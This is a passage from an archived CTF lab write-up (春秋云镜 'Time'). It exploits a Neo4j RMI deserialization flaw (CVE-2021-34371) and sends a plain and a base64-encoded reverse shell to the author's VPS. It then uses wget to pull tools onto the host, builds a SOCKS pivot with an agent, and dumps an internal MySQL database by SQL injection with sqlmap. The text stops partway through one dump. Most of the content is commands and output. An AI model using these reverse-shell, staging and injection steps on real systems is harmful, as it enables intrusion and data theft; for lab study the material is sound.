---
title: 春秋云镜Time
author: Kwansh_RL
blog_name: Kwansh_RL's blog
blog_url: https://3a0.top/
source_url: https://3a0.top/p/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9Ctime
published_at: '2025-11-08'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Cyberspace Security
- CTF
- Web Security
- AI Security
- Penetration Testing
- Offensive
- 春秋云镜
- 内网渗透
summary: 算是一次尝试，学到了挺多，后面的复盘版本会写的更多，更有逻辑，内容也会更丰富
license: 版权归原作者所有
content_hash: sha256:1cabdcc8d4606819e90383f0231d4f3db5fe6193d2ec75fcf8129bea6cf3bf00
---

> **原文标题**：春秋云镜Time
> **作者 / 博客**：Kwansh_RL（[Kwansh_RL's blog](https://3a0.top/)）
> **原文链接**：<https://3a0.top/p/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9Ctime>
> **发布日期**：2025-11-08 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## flag1

fscan扫一下

```bash
E:\CTFFIT\ONE-FOX集成工具箱_V8公开版_by狐狸\gui_scan\fscan>fscan -h 39.99.143.95

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
39.99.143.95:7687 open
39.99.143.95:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle https://39.99.143.95:7687 code:400 len:50     title:None
已完成 2/2
[*] 扫描结束,耗时: 45.7250451s
```

发现有7687端口，这里没有什么破绽，通过搜索可以知道7687是neo4j的运行端口
<https://www.cnblogs.com/Kawakaze777/p/18153842>

是这个漏洞，直接在本地用jar包打exp，弹shell到自己的vps上

```bash
PS D:\Edge\CVE-2021-34371.jar-main\CVE-2021-34371.jar-main> java -jar rhino_gadget.jar rmi://39.99.143.95:1337 "sh -i >& /dev/tcp/38.55.99.185/7777 0>&1"
Trying to enumerate server bindings:
Found binding: shell
[+] Found valid binding, proceeding to exploit
[+] Caught an unmarshalled exception, this is expected.
RemoteException occurred in server thread; nested exception is:
        java.rmi.UnmarshalException: error unmarshalling arguments; nested exception is:
        java.io.IOException
[+] Exploit completed
```

这里我直接弹shell不起作用，很是怪异，后面查阅资料，发现这里需要通过base64编码解码传递弹shell的信息，才能过成功

```bash
PS D:\Edge\CVE-2021-34371.jar-main\CVE-2021-34371.jar-main> java -jar rhino_gadget.jar rmi://39.99.143.95:1337 "bash -c {echo,c2ggLWkgPiYgL2Rldi90Y3AvMzguNTUuOTkuMTg1Lzc3NzcgMD4mMQ==}|{base64,-d}|{bash,-i}"
Trying to enumerate server bindings:
Found binding: shell
[+] Found valid binding, proceeding to exploit
[+] Caught an unmarshalled exception, this is expected.
RemoteException occurred in server thread; nested exception is:
        java.rmi.UnmarshalException: error unmarshalling arguments; nested exception is:
        java.io.IOException
[+] Exploit completed
```

接下来在vps上进行操作

```bash
root@dkhkdB44QUxpXagmmGyT:~/neoj4# nc -lnvp 7777
Listening on 0.0.0.0 7777
Connection received on 39.99.143.95 49118
sh: 0: can't access tty; job control turned off
$ whoami
neo4j
$
$ script -qc /bin/bash /dev/null
neo4j@ubuntu:/$
```

可以看到已经成功弹到并且稳定shell了，拿flag01

```bash
neo4j@ubuntu:~$ cat f*
cat f*
 ██████████ ██
░░░░░██░░░ ░░
    ░██     ██ ██████████   █████
    ░██    ░██░░██░░██░░██ ██░░░██
    ░██    ░██ ░██ ░██ ░██░███████
    ░██    ░██ ░██ ░██ ░██░██░░░░
    ░██    ░██ ███ ░██ ░██░░██████
    ░░     ░░ ░░░  ░░  ░░  ░░░░░░

flag01: flag{ed2ae7bf-93c3-41ac-ad44-26c428d41218}

Do you know the authentication process of Kerberos?
......This will be the key to your progress.
```

## flag2

接下来需要传fscan和搭建内网代理的东西上去，使用wget

这里把你要传的都放在自己vps的/var/www/html目录下，然后启动python的web服务

```bash
root@dkhkdB44QUxpXagmmGyT:/var/www/html# ls
fscan  linux_x64_agent
root@dkhkdB44QUxpXagmmGyT:/var/www/html# cd /
root@dkhkdB44QUxpXagmmGyT:/# cd /var/www/html
root@dkhkdB44QUxpXagmmGyT:/var/www/html# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
39.99.143.95 - - [16/Nov/2025 16:59:14] "GET /fscan HTTP/1.1" 200 -
```

然后在目标机器的shell上面wget即可

```bash
neo4j@ubuntu:/tmp$ wget 38.55.99.185/fscan
wget 38.55.99.185/fscan
--2025-11-16 17:01:01--  http://38.55.99.185/fscan
Connecting to 38.55.99.185:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 7100304 (6.8M) [application/octet-stream]
Saving to: ‘fscan’

fscan               100%[===================>]   6.77M  13.0MB/s    in 0.5s

2025-11-16 17:01:02 (13.0 MB/s) - ‘fscan’ saved [7100304/7100304]

neo4j@ubuntu:/tmp$ ifconfig
ifconfig
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.22.6.36  netmask 255.255.0.0  broadcast 172.22.255.255
        inet6 fe80::216:3eff:fe32:3b4c  prefixlen 64  scopeid 0x20<link>
        ether 00:16:3e:32:3b:4c  txqueuelen 1000  (Ethernet)
        RX packets 133387  bytes 178374703 (178.3 MB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 28601  bytes 4972987 (4.9 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 1336  bytes 123734 (123.7 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 1336  bytes 123734 (123.7 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

看到内网的网段，直接使用fscan进行扫描

```bash
neo4j@ubuntu:/tmp$ chmod +x fscan
chmod +x fscan

neo4j@ubuntu:/tmp$ ./fscan -h 172.22.6.36/24
./fscan -h 172.22.6.36/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
trying RunIcmp2
The current user permissions unable to send icmp packets
start ping
(icmp) Target 172.22.6.12     is alive
(icmp) Target 172.22.6.25     is alive
(icmp) Target 172.22.6.36     is alive
(icmp) Target 172.22.6.38     is alive
[*] Icmp alive hosts len is: 4
172.22.6.12:88 open
172.22.6.25:445 open
172.22.6.12:445 open
172.22.6.25:139 open
172.22.6.12:139 open
172.22.6.25:135 open
172.22.6.12:135 open
172.22.6.38:80 open
172.22.6.38:22 open
172.22.6.36:7687 open
172.22.6.36:22 open
[*] alive ports len is: 11
start vulscan
[*] NetInfo
[*]172.22.6.12
   [->]DC-PROGAME
   [->]172.22.6.12
[*] NetBios 172.22.6.25     XIAORANG\WIN2019
[*] NetInfo
[*]172.22.6.25
   [->]WIN2019
   [->]172.22.6.25
[*] WebTitle http://172.22.6.38        code:200 len:1531   title:后台登录
[*] NetBios 172.22.6.12     [+] DC:DC-PROGAME.xiaorang.lab       Windows Server 2016 Datacenter 14393
[*] OsInfo 172.22.6.12	(Windows Server 2016 Datacenter 14393)
[*] WebTitle https://172.22.6.36:7687  code:400 len:50     title:None
已完成 11/11
[*] 扫描结束,耗时: 12.294552591s
```

可以发现四台存活的内网主机，36这台已经被我们getshell了，接下来进行内网代理的搭建

```bash
neo4j@ubuntu:/tmp$ ./linux_x64_agent -c 38.55.99.185:1111
./linux_x64_agent -c 38.55.99.185:1111
2025/11/16 17:17:51 [*] Starting agent node actively.Connecting to 38.55.99.185:1111
```

```bash
[*] Starting admin node on port 1111

    .-')    .-') _                  ('\ .-') /'  ('-.      ('\ .-') /'  ('-.
   ( OO ). (  OO) )                  '.( OO ),' ( OO ).-.   '.( OO ),' ( OO ).-.
   (_)---\_)/     '._  .-'),-----. ,--./  .--.   / . --. /,--./  .--.   / . --. /  ,--.   ,--.
   /    _ | |'--...__)( OO'  .-.  '|      |  |   | \-.  \ |      |  |   | \-.  \    \  '.'  /
   \  :' '. '--.  .--'/   |  | |  ||  |   |  |,.-'-'  |  ||  |   |  |,.-'-'  |  | .-')     /
    '..'''.)   |  |   \_) |  |\|  ||  |.'.|  |_)\| |_.'  ||  |.'.|  |_)\| |_.'  |(OO  \   /
   .-._)   \   |  |     \ |  | |  ||         |   |  .-.  ||         |   |  .-.  | |   /  /\_
   \       /   |  |      ''  '-'  '|   ,'.   |   |  | |  ||   ,'.   |   |  | |  | '-./  /.__)
    '-----'    '--'        '-----' '--'   '--'   '--' '--''--'   '--'   '--' '--'   '--'
			            { v2.2  Author:ph4ntom }
[*] Waiting for new connection...
[*] Connection from node 39.99.143.95:34284 is set up successfully! Node id is 0
(admin) >> use 0
(node 0) >> socks 1123
[*] Trying to listen on 0.0.0.0:1123......
[*] Waiting for agent's response......
[*] Socks start successfully!
(node 0) >>
```

先访问上面扫到的web端，是存在sql注入的

hackbar直接抓包，然后用sqlmap干他就行了

```bash
POST /index.php HTTP/1.1
Origin: http://172.22.6.38
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://172.22.6.38/index.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9

password=123&username=admin
```

这个包缺少一个host，加上即可

```bash
POST /index.php HTTP/1.1
Host: 172.22.6.38
Origin: http://172.22.6.38
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://172.22.6.38/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9

password=123&username=admin
```

```bash
┌──(root㉿kali)-[/home/kali]
└─# proxychains sqlmap -r test.txt --dbs
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.9.8#stable}
|_ -| . [.]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 17:40:23 /2025-11-16/

[17:40:23] [INFO] parsing HTTP request from 'test.txt'
[17:40:24] [INFO] testing connection to the target URL
[proxychains] Strict chain  ...  38.55.99.185:1123 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:24] [INFO] checking if the target is protected by some kind of WAF/IPS
[17:40:24] [INFO] testing if the target URL content is stable22.6.38:80
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:25] [INFO] target URL content is stable
[17:40:25] [INFO] testing if POST parameter 'password' is dynamic
[17:40:25] [WARNING] POST parameter 'password' does not appear to be dynamic
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:25] [WARNING] heuristic (basic) test shows that POST parameter 'password' might not be injectable
[17:40:25] [INFO] testing for SQL injection on POST parameter 'password'
[17:40:25] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  OK
 ...  172.22.6.38:80  ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:26] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[17:40:27] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:28] [INFO] testing 'PostgreSQL AND error-based - WHERE or HAVING clause'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:29] [INFO] testing 'Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (IN)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:30] [INFO] testing 'Oracle AND error-based - WHERE or HAVING clause (XMLType)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:31] [INFO] testing 'Generic inline queries'  ...  172.22.6.38:80
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:31] [INFO] testing 'PostgreSQL > 8.1 stacked queries (comment)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:32] [INFO] testing 'Microsoft SQL Server/Sybase stacked queries (comment)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:34] [INFO] testing 'Oracle stacked queries (DBMS_PIPE.RECEIVE_MESSAGE - comment)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:34] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:40:46] [INFO] POST parameter 'password' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] y
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] y
[17:41:11] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[17:41:11] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:41:16] [INFO] target URL appears to be UNION injectable with 3 columns
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:41:16] [INFO] POST parameter 'password' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
POST parameter 'password' is vulnerable. Do you want to keep testing the others (if any)? [y/N]  ...  OK
y
[17:41:20] [INFO] testing if POST parameter 'username' is dynamic
[17:41:20] [WARNING] POST parameter 'username' does not appear to be dynamic
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:41:21] [WARNING] heuristic (basic) test shows that POST parameter 'username' might not be injectable
[17:41:21] [INFO] testing for SQL injection on POST parameter 'username'
[17:41:21] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  OK
 ...  172.22.6.38:80  ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:41:22] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[17:41:22] [INFO] testing 'Generic inline queries'  ...  172.22.6.38:80
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
it is recommended to perform only basic UNION tests if there is not at least one other (potential) technique found. Do you want to reduce the number of requests? [Y/n] y
[17:41:24] [INFO] testing 'Generic UNION query (NULL) - 1 to 10 columns'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[17:41:27] [WARNING] POST parameter 'username' does not seem to be injectable
sqlmap identified the following injection point(s) with a total of 91 HTTP(s) requests:
---
Parameter: password (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: password=123' AND (SELECT 4599 FROM (SELECT(SLEEP(5)))dclH) AND 'mSzJ'='mSzJ&username=admin

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: password=123' UNION ALL SELECT NULL,CONCAT(0x71626a6b71,0x774e6565764e756b626f6c73465a6a5a6b4a79504f6e7752656c6e5458446a6e6951476675426455,0x716a787871),NULL-- -&username=admin
---
[17:41:27] [INFO] the back-end DBMS is MySQL
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 web server operating system: Linux Ubuntu 20.10 or 20.04 or 19.10 (focal or eoan)
web application technology: Apache 2.4.41
back-end DBMS: MySQL >= 5.0.12
[17:41:28] [INFO] fetching database names
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
available databases [5]:
[*] information_schema
[*] mysql
[*] oa_db
[*] performance_schema
[*] sys

[17:41:28] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/172.22.6.38'

[*] ending @ 17:41:28 /2025-11-16/

┌──(root㉿kali)-[/home/kali]
└─# proxychains sqlmap -r test.txt -D oa_db --table
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.9.8#stable}
|_ -| . ["]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

Usage: python3 sqlmap [options]

sqlmap: error: ambiguous option: --table (--table-prefix, --tables?)

┌──(root㉿kali)-[/home/kali]
└─# proxychains sqlmap -r test.txt -D oa_db --tables
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.9.8#stable}
|_ -| . ["]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 17:41:52 /2025-11-16/

[17:41:52] [INFO] parsing HTTP request from 'test.txt'
[17:41:52] [INFO] resuming back-end DBMS 'mysql'
[17:41:52] [INFO] testing connection to the target URL
[proxychains] Strict chain  ...  38.55.99.185:1123 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  172.22.6.38:80  ...  OK
 ...  OK
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: password (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: password=123' AND (SELECT 4599 FROM (SELECT(SLEEP(5)))dclH) AND 'mSzJ'='mSzJ&username=admin

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: password=123' UNION ALL SELECT NULL,CONCAT(0x71626a6b71,0x774e6565764e756b626f6c73465a6a5a6b4a79504f6e7752656c6e5458446a6e6951476675426455,0x716a787871),NULL-- -&username=admin
---
[17:41:52] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 19.10 or 20.10 or 20.04 (eoan or focal)
web application technology: Apache 2.4.41
back-end DBMS: MySQL >= 5.0.12
[17:41:52] [INFO] fetching tables for database: 'oa_db'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80 Database: oa_db
[3 tables]
+------------+
| oa_admin   |
| oa_f1Agggg |
| oa_users   |
+------------+

[17:41:52] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/172.22.6.38'

[*] ending @ 17:41:52 /2025-11-16/

```

这里有flag文件，直接读取即可

```bash
┌──(root㉿kali)-[/home/kali]
└─# proxychains sqlmap -r test.txt -D oa_db -T oa_f1Agggg --dump
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.9.8#stable}
|_ -| . ["]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 17:44:18 /2025-11-16/

[17:44:18] [INFO] parsing HTTP request from 'test.txt'
[17:44:18] [INFO] resuming back-end DBMS 'mysql'
[17:44:18] [INFO] testing connection to the target URL
[proxychains] Strict chain  ...  38.55.99.185:1123 [proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  172.22.6.38:80  ...  OK
 ...  OK
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: password (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: password=123' AND (SELECT 4599 FROM (SELECT(SLEEP(5)))dclH) AND 'mSzJ'='mSzJ&username=admin

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: password=123' UNION ALL SELECT NULL,CONCAT(0x71626a6b71,0x774e6565764e756b626f6c73465a6a5a6b4a79504f6e7752656c6e5458446a6e6951476675426455,0x716a787871),NULL-- -&username=admin
---
[17:44:19] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 20.04 or 19.10 or 20.10 (eoan or focal)
web application technology: Apache 2.4.41
back-end DBMS: MySQL >= 5.0.12
[17:44:19] [INFO] fetching columns for table 'oa_f1Agggg' in database 'oa_db'
[17:44:19] [INFO] fetching entries for table 'oa_f1Agggg' in database 'oa_db'
[proxychains] Strict chain  ...  38.55.99.185:1123  ...  172.22.6.38:80  ...  OK
 ...  OK
Database: oa_db
Table: oa_f1Agggg
[1 entry]
+----+--------------------------------------------+
| id | flag02                                     |
+----+--------------------------------------------+
| 1  | flag{b142f5ce-d9b8-4b73-9012-ad75175ba029} |
+----+--------------------------------------------+

[17:44:19] [INFO] table 'oa_db.oa_f1Agggg' dumped to CSV file '/root/.local/share/sqlmap/output/172.22.6.38/dump/oa_db/oa_f1Agggg.csv'
[17:44:19] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/172.22.6.38'

[*] ending @ 17:44:19 /2025-11-16/
```

再看另外两个表

```bash
┌──(root㉿kali)-[/home/kali]
└─# proxychains sqlmap -r test.txt -D oa_db -T oa_admin --dump
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
        ___
       __H__
